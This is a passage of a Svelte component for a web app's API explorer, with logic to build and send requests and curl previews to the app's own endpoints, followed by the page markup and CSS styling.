  $: CATEGORIES = ALL_CATEGORIES.filter(c => !c.adminOnly || isAdmin)

  $: visibleEndpointsForCat = (id) =>
    ENDPOINTS.filter(e => e.cat === id && (!e.adminOnly || isAdmin))

  function catCount(id) {
    return visibleEndpointsForCat(id).length
  }

  // Per-endpoint reactive field values stored as { [id]: { [field]: value } }
  let fieldValues = {}
  // Raw JSON body override per endpoint (for complex nested bodies)
  let rawBodyValues = {}

  function getField(id, name) {
    return (fieldValues[id] || {})[name] || ''
  }
  function setField(id, name, val) {
    if (!fieldValues[id]) fieldValues[id] = {}
    fieldValues[id][name] = val
    fieldValues = fieldValues  // trigger reactivity
  }

  // _fv is passed explicitly so Svelte tracks fieldValues as a template dependency
  function buildUrl(ep, _fv) {
    let path = ep.path
    const pathParams = ep.params.filter(p => p.in === 'path')
    for (const p of pathParams) {
      const v = getField(ep.id, p.name)
      path = path.replace(`{${p.name}}`, v ? encodeURIComponent(v) : `{${p.name}}`)
    }
    const queryParams = ep.params.filter(p => p.in === 'query' && getField(ep.id, p.name))
    if (queryParams.length) {
      const qs = queryParams.map(p => `${encodeURIComponent(p.name)}=${encodeURIComponent(getField(ep.id, p.name))}`).join('&')
      path += '?' + qs
    }
    return baseUrl + path
  }

  function buildBody(ep, _fv) {
    if (ep.rawBody) {
      return rawBodyValues[ep.id] !== undefined ? rawBodyValues[ep.id] : ep.rawBody
    }
    const bodyParams = ep.params.filter(p => p.in === 'body')
    if (!bodyParams.length) return null
    const obj = {}
    for (const p of bodyParams) {
      const v = getField(ep.id, p.name)
      if (!v && !p.required) continue
      try { obj[p.name] = JSON.parse(v) } catch { obj[p.name] = v }
    }
    return JSON.stringify(obj, null, 2)
  }

  function buildHeaders(ep) {
    const h = { 'Content-Type': 'application/json' }
    if (apiKey.trim()) h['X-API-Key'] = apiKey.trim()
    if (!ep.params.some(p => p.in === 'body')) delete h['Content-Type']
    return h
  }

  function buildCurl(ep, _fv) {
    const url = buildUrl(ep, _fv)
    const headers = buildHeaders(ep)
    const body = buildBody(ep, _fv)
    let cmd = `curl -s -X ${ep.method} '${url}'`
    for (const [k, v] of Object.entries(headers)) {
      cmd += ` \\\n  -H '${k}: ${v}'`
    }
    if (body) {
      let oneline
      try { oneline = JSON.stringify(JSON.parse(body)) } catch { oneline = body.replace(/\n/g, ' ') }
      cmd += ` \\\n  -d '${oneline}'`
    }
    return cmd
  }

  async function tryIt(ep) {
    results[ep.id] = { loading: true, status: null, body: null, elapsed: null }
    results = results

    const url = buildUrl(ep, fieldValues)
    const headers = buildHeaders(ep)
    const rawBody = buildBody(ep, fieldValues)

    const t0 = performance.now()
    try {
      const res = await fetch(url, {
        method: ep.method,
        headers,
        credentials: 'include',
        body: rawBody || undefined,
      })
      const elapsed = Math.round(performance.now() - t0)
      let body
      const ct = res.headers.get('Content-Type') || ''
      if (ct.includes('application/json')) {
        body = await res.json()
        body = JSON.stringify(body, null, 2)
      } else {
        body = await res.text()
      }
      results[ep.id] = { loading: false, status: res.status, body, elapsed }
    } catch (e) {
      results[ep.id] = { loading: false, status: 0, body: e.message, elapsed: Math.round(performance.now() - t0) }
    }
    results = results
  }

  function statusClass(s) {
    if (!s) return ''
    if (s >= 200 && s < 300) return 'status-ok'
    if (s >= 400 && s < 500) return 'status-warn'
    return 'status-err'
  }

  $: visibleEndpoints = ENDPOINTS.filter(e => e.cat === activeCategory && (!e.adminOnly || isAdmin))
</script>

<div class="api-root">

  <!-- ── Sidebar ── -->
  <nav class="api-nav">
    <div class="nav-brand">API EXPLORER</div>

    <div class="key-box">
      <label class="key-label">X-API-KEY</label>
      <input
        type="password"
        class="key-input"
        bind:value={apiKey}
        placeholder="Paste key, or leave blank to use session auth"
        autocomplete="off"
      />
      {#if apiKey}
        <span class="key-badge active">KEY SET</span>
      {:else}
        <span class="key-badge">SESSION AUTH</span>
      {/if}
    </div>

    <div class="nav-section-label">ENDPOINTS</div>
    {#each CATEGORIES as cat}
      <button
        class="nav-item"
        class:active={activeCategory === cat.id}
        on:click={() => { activeCategory = cat.id; expandedId = null }}
      >
        <span class="nav-icon">{cat.icon}</span>
        <span class="nav-label">{cat.label}</span>
        <span class="nav-count">{catCount(cat.id)}</span>
      </button>
    {/each}

    <div class="nav-footer">
      <span class="nav-footer-line">Auth: <code>X-API-Key: &lt;key&gt;</code></span>
      <span class="nav-footer-line">Base: <code>{baseUrl || location.origin}</code></span>
    </div>
  </nav>

  <!-- ── Endpoint list ── -->
  <div class="api-main">
    <div class="ep-list">
      {#each visibleEndpoints as ep (ep.id)}
        {@const expanded = expandedId === ep.id}
        {@const res = results[ep.id]}

        <div class="ep-card" class:expanded>
          <!-- Header row (click to toggle) -->
          <button class="ep-header" on:click={() => expandedId = expanded ? null : ep.id}>
            <span class="method-badge" style="color:{METHOD_COLOR[ep.method]};border-color:{METHOD_COLOR[ep.method]}22">
              {ep.method}
            </span>
            <code class="ep-path">{ep.path}</code>
            <span class="ep-title">{ep.title}</span>
            {#if ep.adminOnly}
              <span class="scope-badge admin-badge">admin</span>
            {:else if ep.scope}
              <span class="scope-badge">scope:{ep.scope}</span>
            {/if}
            <span class="ep-chevron">{expanded ? '▾' : '▸'}</span>
          </button>

          <!-- Expanded body -->
          {#if expanded}
            <div class="ep-body">
              <p class="ep-desc">{ep.desc}</p>

              {#if ep.rawBody}
                <div class="params-section">
                  <div class="params-label">REQUEST BODY <span style="font-weight:400;opacity:.6">(JSON — edit below)</span></div>
                  <textarea
                    class="param-input param-textarea raw-body-ta"
                    rows="20"
                    value={rawBodyValues[ep.id] !== undefined ? rawBodyValues[ep.id] : ep.rawBody}
                    on:input={e => { rawBodyValues[ep.id] = e.target.value; rawBodyValues = rawBodyValues }}
                    spellcheck="false"
                  ></textarea>
                </div>
              {:else if ep.params.length}
                <div class="params-section">
                  <div class="params-label">PARAMETERS</div>
                  <div class="params-grid">
                    {#each ep.params as p}
                      <div class="param-row">
                        <div class="param-meta">
                          <span class="param-name">{p.name}</span>
                          <span class="param-in">{p.in}</span>
                          {#if p.required}<span class="param-req">required</span>{/if}
                        </div>
                        {#if p.type === 'textarea'}
                          <textarea
                            class="param-input param-textarea"
                            placeholder={p.placeholder}
                            value={getField(ep.id, p.name)}
                            on:input={e => setField(ep.id, p.name, e.target.value)}
                            rows="3"
                          ></textarea>
                        {:else}
                          <input
                            type="text"
                            class="param-input"
                            placeholder={p.placeholder}
                            value={getField(ep.id, p.name)}
                            on:input={e => setField(ep.id, p.name, e.target.value)}
                          />
                        {/if}
                      </div>
                    {/each}
                  </div>
                </div>
              {/if}

              <!-- Request preview -->
              <div class="req-panel">
                <div class="req-panel-tabs">
                  <span class="req-panel-label">REQUEST</span>
                </div>
                <pre class="req-body">{buildCurl(ep, fieldValues)}</pre>
                <div class="req-headers">
                  {#each Object.entries(buildHeaders(ep)) as [k, v]}
                    <div class="req-header-row">
                      <span class="req-hk">{k}</span>
                      <span class="req-hv">{k === 'X-API-Key' ? v.slice(0,8) + '…' : v}</span>
                    </div>
                  {/each}
                  {#if buildBody(ep, fieldValues)}
                    <div class="req-header-row body-row">
                      <span class="req-hk">body</span>
                      <pre class="req-body-inline">{buildBody(ep, fieldValues)}</pre>
                    </div>
                  {/if}
                </div>
              </div>

              <!-- Try it button -->
              <button
                class="try-btn"
                on:click={() => tryIt(ep)}
                disabled={res?.loading}
              >
                {#if res?.loading}
                  <span class="spin">◌</span> SENDING…
                {:else}
                  ▶ SEND REQUEST
                {/if}
              </button>

              <!-- Response panel -->
              {#if res && !res.loading}
                <div class="response-panel">
                  <div class="response-meta">
                    <span class="response-label">RESPONSE</span>
                    <span class="status-chip {statusClass(res.status)}">{res.status || 'ERR'}</span>
                    <span class="elapsed">{res.elapsed}ms</span>
                  </div>
                  <pre class="response-body">{res.body}</pre>
                </div>
              {/if}

            </div>
          {/if}
        </div>
      {/each}
    </div>
  </div>
</div>

<style>
  .api-root {
    display: flex;
    height: 100%;
    min-height: 0;
    background: var(--bg);
    font-family: var(--mono);
    overflow: hidden;
  }

  /* ── Sidebar ── */
  .api-nav {
    width: 240px;
    flex-shrink: 0;
    background: var(--bg-2);
    border-right: 1px solid var(--border);
    display: flex;
    flex-direction: column;
    overflow-y: auto;
    padding-bottom: 2rem;
  }
  .nav-brand {
    font-size: 0.62rem;
    font-weight: 700;
    letter-spacing: 0.18em;
    color: var(--text-3);
    padding: 1.1rem 1.2rem 0.9rem;
    border-bottom: 1px solid var(--border);
  }
  .key-box {
    padding: 0.75rem 1rem;
    border-bottom: 1px solid var(--border);
    display: flex;
    flex-direction: column;
    gap: 0.3rem;
  }
  .key-label {
    font-size: 0.58rem;
    letter-spacing: 0.12em;
    color: var(--text-3);
    font-weight: 700;
  }
  .key-input {
    width: 100%;
    background: var(--bg-3);
    border: 1px solid var(--border);
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.68rem;
    padding: 0.35rem 0.5rem;
    border-radius: 4px;
    outline: none;
  }
  .key-input:focus { border-color: var(--accent); }
  .key-badge {
    font-size: 0.55rem;
    letter-spacing: 0.12em;
    color: var(--text-3);
    padding: 0.15rem 0.4rem;
    border: 1px solid var(--border);
    border-radius: 3px;
    align-self: flex-start;
  }
  .key-badge.active {
    color: #4ade80;
    border-color: #4ade8044;
    background: #4ade8012;
  }
  .nav-section-label {
    font-size: 0.55rem;
    letter-spacing: 0.15em;
    color: var(--text-3);
    padding: 0.8rem 1.2rem 0.35rem;
    font-weight: 700;
  }
  .nav-item {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    width: 100%;
    text-align: left;
    padding: 0.42rem 1.2rem;
    background: none;
    border: none;
    color: var(--text-3);
    font-family: var(--mono);
    font-size: 0.72rem;
    cursor: pointer;
    transition: color 0.12s, background 0.12s;
    border-left: 2px solid transparent;
  }
  .nav-item:hover { color: var(--text-2); background: rgba(255,255,255,0.03); }
  .nav-item.active { color: var(--text); border-left-color: var(--accent); background: rgba(255,255,255,0.05); }
  .nav-icon { font-size: 0.58rem; opacity: 0.6; }
  .nav-label { flex: 1; }
  .nav-count {
    font-size: 0.6rem;
    color: var(--text-3);
    background: var(--bg-3);
    border: 1px solid var(--border);
    padding: 0.05rem 0.35rem;
    border-radius: 3px;
  }
  .nav-footer {
    margin-top: auto;
    padding: 1rem 1rem 0;
    display: flex;
    flex-direction: column;
    gap: 0.25rem;
    border-top: 1px solid var(--border);
  }
  .nav-footer-line { font-size: 0.58rem; color: var(--text-3); }
  .nav-footer-line code { color: var(--text-2); font-size: 0.56rem; }

  /* ── Main ── */
  .api-main {
    flex: 1;
    min-width: 0;
    overflow-y: auto;
    padding: 1.2rem 1.5rem 3rem;
  }
  .ep-list {
    display: flex;
    flex-direction: column;
    gap: 0.45rem;
    max-width: 900px;
  }

  /* ── Endpoint card ── */
  .ep-card {
    border: 1px solid var(--border);
    border-radius: 6px;
    overflow: hidden;
    background: var(--bg-2);
    transition: border-color 0.15s;
  }
  .ep-card.expanded { border-color: var(--border-h); }
  .ep-header {
    display: flex;
    align-items: center;
    gap: 0.7rem;
    width: 100%;
    background: none;
    border: none;
    padding: 0.6rem 0.9rem;
    cursor: pointer;
    text-align: left;
    color: var(--text-2);
    font-family: var(--mono);
    font-size: 0.75rem;
    transition: background 0.1s;
  }
  .ep-header:hover { background: rgba(255,255,255,0.03); }
  .method-badge {
    font-size: 0.62rem;
    font-weight: 700;
    letter-spacing: 0.06em;
    border: 1px solid transparent;
    padding: 0.12rem 0.45rem;
    border-radius: 3px;
    min-width: 52px;
    text-align: center;
    flex-shrink: 0;
  }
  .ep-path {
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.72rem;
    flex-shrink: 0;
  }
  .ep-title {
    color: var(--text-2);
    font-size: 0.68rem;
    opacity: 0.7;
    flex: 1;
    white-space: nowrap;
    overflow: hidden;
    text-overflow: ellipsis;
  }
  .scope-badge {
    font-size: 0.55rem;
    color: var(--text-3);
    border: 1px solid var(--border);
    padding: 0.1rem 0.4rem;
    border-radius: 3px;
    flex-shrink: 0;
  }
  .admin-badge {
    color: #f59e0b;
    border-color: rgba(245,158,11,0.35);
  }
  .ep-chevron { color: var(--text-3); font-size: 0.7rem; flex-shrink: 0; }

  /* ── Expanded body ── */
  .ep-body {
    border-top: 1px solid var(--border);
    padding: 1rem 1.2rem 1.2rem;
    display: flex;
    flex-direction: column;
    gap: 0.9rem;
  }
  .ep-desc {
    font-size: 0.75rem;
    color: var(--text-2);
    line-height: 1.6;
    margin: 0;
  }

  /* ── Parameters ── */
  .params-section { display: flex; flex-direction: column; gap: 0.5rem; }
  .params-label {
    font-size: 0.58rem;
    letter-spacing: 0.12em;
    color: var(--text-3);
    font-weight: 700;
  }
  .params-grid { display: flex; flex-direction: column; gap: 0.5rem; }
  .param-row {
    display: grid;
    grid-template-columns: 180px 1fr;
    gap: 0.6rem;
    align-items: start;
  }
  .param-meta {
    display: flex;
    flex-direction: column;
    gap: 0.2rem;
    padding-top: 0.3rem;
  }
  .param-name { font-size: 0.72rem; color: var(--text); }
  .param-in {
    font-size: 0.58rem;
    color: var(--accent);
    letter-spacing: 0.06em;
  }
  .param-req {
    font-size: 0.55rem;
    color: #ef4444;
    letter-spacing: 0.08em;
  }
  .param-input {
    width: 100%;
    background: var(--bg-3);
    border: 1px solid var(--border);
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.72rem;
    padding: 0.35rem 0.6rem;
    border-radius: 4px;
    outline: none;
    transition: border-color 0.12s;
  }
  .param-input:focus { border-color: var(--accent); }
  .param-textarea { resize: vertical; min-height: 60px; line-height: 1.5; }
  .raw-body-ta { font-family: var(--mono); font-size: 0.78rem; min-height: 320px; width: 100%; box-sizing: border-box; tab-size: 2; }

  /* ── URL preview ── */
  .url-preview {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    background: var(--bg);
    border: 1px solid var(--border);
    border-radius: 4px;
    padding: 0.4rem 0.7rem;
    overflow-x: auto;
  }
  .url-method { font-size: 0.65rem; font-weight: 700; flex-shrink: 0; }
  .url-path {
    font-size: 0.68rem;
    color: var(--text-2);
    word-break: break-all;
  }

  /* ── Request preview panel ── */
  .req-panel {
    background: var(--bg);
    border: 1px solid var(--border);
    border-radius: 4px;
    overflow: hidden;
  }
  .req-panel-tabs {
    display: flex;
    align-items: center;
    gap: 0.6rem;
    padding: 0.35rem 0.8rem;
    border-bottom: 1px solid var(--border);
    background: var(--bg-2);
  }
  .req-panel-label {
    font-size: 0.58rem;
    letter-spacing: 0.12em;
    color: var(--text-3);
    font-weight: 700;
  }
  .req-body {
    font-family: var(--mono);
    font-size: 0.68rem;
    color: #a5f3fc;
    padding: 0.7rem 0.9rem;
    margin: 0;
    white-space: pre;
    overflow-x: auto;
    border-bottom: 1px solid var(--border);
    line-height: 1.6;
  }
  .req-headers {
    display: flex;
    flex-direction: column;
    gap: 0;
  }
  .req-header-row {
    display: flex;
    align-items: baseline;
    gap: 0.7rem;
    padding: 0.28rem 0.9rem;
    border-bottom: 1px solid rgba(255,255,255,0.04);
    font-size: 0.68rem;
  }
  .req-header-row:last-child { border-bottom: none; }
  .req-hk {
    color: var(--text-3);
    min-width: 110px;
    flex-shrink: 0;
    font-size: 0.63rem;
    letter-spacing: 0.04em;
  }
  .req-hv { color: var(--text-2); }
  .body-row { align-items: flex-start; }
  .req-body-inline {
    font-family: var(--mono);
    font-size: 0.68rem;
    color: var(--text-2);
    margin: 0;
    white-space: pre-wrap;
    word-break: break-all;
  }

  /* ── Try button ── */
  .try-btn {
    align-self: flex-start;
    background: var(--accent);
    color: #fff;
    border: none;
    border-radius: 4px;
    padding: 0.4rem 1rem;
    font-family: var(--mono);
    font-size: 0.7rem;
    font-weight: 700;
    letter-spacing: 0.06em;
    cursor: pointer;
    transition: opacity 0.12s;
    display: flex;
    align-items: center;
    gap: 0.4rem;
  }
  .try-btn:hover:not(:disabled) { opacity: 0.85; }
  .try-btn:disabled { opacity: 0.5; cursor: not-allowed; }

  .spin { display: inline-block; animation: rot 0.8s linear infinite; }
  @keyframes rot { to { transform: rotate(360deg); } }

  /* ── Response ── */
  .response-panel {
    background: var(--bg);
    border: 1px solid var(--border);
    border-radius: 4px;
    overflow: hidden;
  }
  .response-meta {
    display: flex;
    align-items: center;
    gap: 0.6rem;
    padding: 0.4rem 0.8rem;
    border-bottom: 1px solid var(--border);
    background: var(--bg-2);
  }
  .response-label {
    font-size: 0.58rem;
    letter-spacing: 0.12em;
    color: var(--text-3);
    font-weight: 700;
    flex: 1;
  }
  .status-chip {
    font-size: 0.65rem;
    font-weight: 700;
    padding: 0.12rem 0.5rem;
    border-radius: 3px;
    border: 1px solid transparent;
  }
  .status-ok   { color: #4ade80; background: #4ade8012; border-color: #4ade8030; }
  .status-warn { color: #facc15; background: #facc1512; border-color: #facc1530; }
  .status-err  { color: #ef4444; background: #ef444412; border-color: #ef444430; }
  .elapsed { font-size: 0.6rem; color: var(--text-3); }
  .response-body {
    font-family: var(--mono);
    font-size: 0.7rem;
    color: #c9d1d9;
    padding: 0.8rem 1rem;
    margin: 0;
    white-space: pre-wrap;
    word-break: break-all;
    max-height: 400px;
    overflow-y: auto;
    line-height: 1.55;
  }
</style>
